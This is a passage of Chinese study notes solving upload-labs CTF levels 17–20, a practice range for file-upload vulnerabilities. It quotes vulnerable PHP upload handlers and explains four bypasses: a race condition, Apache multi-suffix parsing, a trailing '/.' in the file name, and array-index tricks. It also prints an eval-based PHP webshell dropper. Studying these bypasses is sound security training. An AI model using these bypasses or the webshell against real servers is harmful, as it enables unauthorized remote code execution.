             rename($upload_file, $img_path);
             $is_upload = true;
        }else{
            $msg = "只允许上传.jpg|.png|.gif类型文件！";
            unlink($upload_file);
        }
    }else{
        $msg = '上传出错！';
    }
}
//rename(string $from, string $to, ?resource $context = null): bool
/*重命名一个文件或目录,尝试把 from 重命名为 to，必要时会在不同目录间移动。如果重命名文件时 to 已经存在，将会覆盖掉它。如果重命名文件夹时 to 已经存在，本函数将导致一个警告。*/

//发现如果上传的符合它的白名单，那就进行重命名，如果不符合，直接删除！解析的机会都没有，这让我想到了条件竞争，如果我在它删除之前就访问这个文件，他就不会删除了。接下来直接实验,上传一个php文件，然后burp抓包发到爆破模块,clear所有选中的字符，Paylod type改为Null payloads,勾选continue indefinitely，number of threads为20。start attack发包，然后用浏览器一直访问1.php，按F5一直刷新，如果在上传的瞬间访问到了，它就无法删除（也可以用burp的爆破不断访问）。这样就成功完成竞争条件攻击。
//tips:因为文件删除和访问需要把控时机，所以有可能攻击长时间也没有成功，需要一定的运气。
```

#### Upload-labs-pass18: ‘竞争条件攻击2+Apache解析漏洞’

```php
//index.php
$is_upload = false;
$msg = null;
if (isset($_POST['submit']))
{
    require_once("./myupload.php");//文件包含
    $imgFileName =time();
    $u = new MyUpload($_FILES['upload_file']['name'], $_FILES['upload_file']['tmp_name'], $_FILES['upload_file']['size'],$imgFileName);
    $status_code = $u->upload(UPLOAD_PATH);
    switch ($status_code) {
        case 1:
            $is_upload = true;
            $img_path = $u->cls_upload_dir . $u->cls_file_rename_to;
            break;
        case 2:
            $msg = '文件已经被上传，但没有重命名。';
            break;
        case -1:
            $msg = '这个文件不能上传到服务器的临时文件存储目录。';
            break;
        case -2:
            $msg = '上传失败，上传目录不可写。';
            break;
        case -3:
            $msg = '上传失败，无法上传该类型文件。';
            break;
        case -4:
            $msg = '上传失败，上传的文件过大。';
            break;
        case -5:
            $msg = '上传失败，服务器已经存在相同名称文件。';
            break;
        case -6:
            $msg = '文件无法上传，文件不能复制到目标目录。';
            break;
        default:
            $msg = '未知错误！';
            break;
    }
}

//myupload.php
class MyUpload{
......
......
......
  var $cls_arr_ext_accepted = array(
      ".doc", ".xls", ".txt", ".pdf", ".gif", ".jpg", ".zip", ".rar", ".7z",".ppt",
      ".html", ".xml", ".tiff", ".jpeg", ".png" );//可用的文件后缀

......
......
......
  /** upload()
   **
   ** Method to upload the file.
   ** This is the only method to call outside the class.
   ** @para String name of directory we upload to
   ** @returns void
  **/
  function upload( $dir ){

    $ret = $this->isUploadedFile();

    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    $ret = $this->setDir( $dir );
    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    $ret = $this->checkExtension();
    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    $ret = $this->checkSize();
    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    // if flag to check if the file exists is set to 1

    if( $this->cls_file_exists == 1 ){

      $ret = $this->checkFileExists();
      if( $ret != 1 ){
        return $this->resultUpload( $ret );
      }
    }

    // if we are here, we are ready to move the file to destination

    $ret = $this->move();
    if( $ret != 1 ){
      return $this->resultUpload( $ret );
    }

    // check if we need to rename the file

    if( $this->cls_rename_file == 1 ){
      $ret = $this->renameFile();
      if( $ret != 1 ){
        return $this->resultUpload( $ret );
      }
    }

    // if we are here, everything worked as planned :)

    return $this->resultUpload( "SUCCESS" );

  }
......
......
......
}
//此关源代码可能有误，我们打开pass18的源代码，打开myuoload.php。在103行的$dir后面加上" '/' "
//Apache解析漏洞：
/*Apache解析漏洞主要是因为Apache默认一个文件可以有多个用.分割得后缀，当最右边的后缀无法识别（mime.types文件中的为合法后缀）则继续向左看，直到碰到合法后缀才进行解析（以最后一个合法后缀为准）
//分析后我们可以利用Apache的解析漏洞，在php文件后加上.7z即'1.php.7z',上传的木马最好为小马即
<?php fputs(fopen('shell.php','w'),'<?php @eval($_POST["a"])?>');?>
//后面的方法与上一关相似，注意访问的文件名为'1.php.7z',连接时文件名为'shell.php'(ps:如果你用的是我给的这个php代码的话)
```

#### Upload-labs-pass19: ‘一个后缀绕过总结’

```php
$is_upload = false;
$msg = null;
if (isset($_POST['submit'])) {
    if (file_exists(UPLOAD_PATH)) {
        $deny_ext = array("php","php5","php4","php3","php2","html","htm","phtml","pht","jsp","jspa","jspx","jsw","jsv","jspf","jtml","asp","aspx","asa","asax","ascx","ashx","asmx","cer","swf","htaccess");

        $file_name = $_POST['save_name'];
        $file_ext =
            pathinfo($file_name,PATHINFO_EXTENSION);

        if(!in_array($file_ext,$deny_ext)) {
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH . '/' .$file_name;
            if (move_uploaded_file($temp_file, $img_path)) {
                $is_upload = true;
            }else{
                $msg = '上传出错！';
            }
        }else{
            $msg = '禁止保存为该类型文件！';
        }

    } else {
        $msg = UPLOAD_PATH . '文件夹不存在,请手工创建！';
    }
}
//因为这是一个文件后缀绕过的总结，方法有不少，但是我这里只讲其中一种。

//pathinfo(string $path, int $flags = PATHINFO_ALL): array|string
/*pathinfo() 返回一个关联数组包含有 path 的信息。返回关联数组还是字符串取决于 flags。 */

//看到19关的页面，明显比前面的多了点东西，多了一个保存名称，没有对上传的文件做判断，只对用户输入的文件名做判断。查看源码，有move_uploaded_file()这样一个函数，它有一个特性，会忽略到文件末尾的'/.',直接上传1.php,将保存的文件名后面加上'/.',即可上传成功。
```

#### Upload-labs-pass20: ‘代码审计+数组’

```php
$is_upload = false;
$msg = null;
if(!empty($_FILES['upload_file'])){
    //检查MIME
    $allow_type = array('image/jpeg','image/png','image/gif');
    if(!in_array($_FILES['upload_file']['type'],$allow_type)){
        $msg = "禁止上传该类型文件!";
    }else{
        //检查文件名
        $file = empty($_POST['save_name']) ? $_FILES['upload_file']['name'] : $_POST['save_name'];//判断保存文件名是否为空，如果为空则用原名字，否则是填写的保存名字
        if (!is_array($file)) {   //检测file文件是否为数组
            $file = explode('.', strtolower($file));//用点分隔文件名并且变成小写，文件名变成一个数组，防止后缀绕过
        }

        $ext = end($file);//取数组最后一项
        $allow_suffix = array('jpg','png','gif');//白名单判断
        if (!in_array($ext, $allow_suffix)) {
            $msg = "禁止上传该后缀文件!";
        }else{
            //reset()函数取数组的第一个元素
            $file_name = reset($file) . '.' . $file[count($file) - 1];//count($file)获取数组中的元素个数，拼接文件名
            $temp_file = $_FILES['upload_file']['tmp_name'];
            $img_path = UPLOAD_PATH . '/' .$file_name;
            if (move_uploaded_file($temp_file, $img_path)) {
                $msg = "文件上传成功！";
                $is_upload = true;
            } else {
                $msg = "文件上传失败！";
            }
        }
    }
}else{
    $msg = "请选择要上传的文件！";
}
//explode(string $separator, string $string, int $limit = PHP_INT_MAX): array
/*此函数返回由字符串组成的数组，每个元素都是 string 的一个子串，它们被字符串 separator 作为边界点分割出来。

//is_array(mixed $value): bool
/*检测变量是否是数组。

//empty(mixed $var): bool
/*判断变量是否为是空。当变量不存在或者它的值等于 false，那么视为空。如果变量不存在，empty() 不会产生警告。

//reset(array|object &$array): mixed
/*reset() 将 array 的内部指针倒回到第一个单元并返回第一个数组单元的值。

//count(Countable|array $value, int $mode = COUNT_NORMAL): int
/*用于数组时，统计数组中元素的数量；用于实现了 Countable 接口的对象时，返回 Countable::count() 方法的返回值。

//end(array|object &$array): mixed
/*end() 将 array 的内部指针移动到最后一个单元并返回其值。

//观察源代码，我们可以发现 if (!is_array($file)) 是一个可以绕过的位置，我们直接传入数组即可绕过该函数，但是我们传入数组的选择极为重要，影响我们的整个绕过。接着重要的点是[$file[count($file) - 1]这个位置，它可以统计元素的数量，下标减一获取的是数组最后一项的值。
/*count($file)=3
/*$file[0]=1.php
/*$file[1]=php
/*$file[2]=null(即传入空值)
/*$file[8]=jpg (其实只需要下标大于等于3即可)
/*end($file)=jpg
分析以上数据，我们传入数组即可绕过if (!is_array($file))，防止我们的文件被分隔。
在end($file)位置的值为$file[8]即'jpg'，成功绕过白名单后缀检测
在[$file[count($file) - 1]位置count($file)的值为3，因为有三个有实值数组元素
所以[$file[count($file) - 1]的值为2，然而$file[2]=null,即我们拿到的$file_name就是$file[0]=1.php再加个'.',但在服务器会自动把'.'去除,所以我们成功绕过了检测

根据以上思路我们有如下解题方法
//保存名字写'1.php',用bp抓包上传，改包成如下图所示，然后发包即可成功绕过
```

![](./images/01.webp)

## 最后

因为笔记图片比较少，如果还有不太清楚的地方，可以参考的文章与视频推荐：

[CSDN博客:Upload-labs-pass 1-19关全解](https://blog.csdn.net/qq_53003652/article/details/129969951)

[b站:文件上传漏洞靶场通关+知识点教程 1-21](%E3%80%90%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E9%9D%B6%E5%9C%BA%EF%BC%88upload-labs%EF%BC%89%E9%80%9A%E5%85%B3+%E7%9F%A5%E8%AF%86%E7%82%B9%E6%95%99%E7%A8%8B(pass1-21)2023%E6%9C%80%E6%96%B0%E7%89%88%EF%BC%88%E8%B6%85%E8%AF%A6%E7%BB%86%EF%BC%89%E3%80%91https://www.bilibili.com/video/BV1JG411Z7jN?p=27&vd_source=4b869c1246b9bf7457a3d4494f7f69c7) tips:因为比我们的20关多一关，注意自己判别，可能会有关卡错位
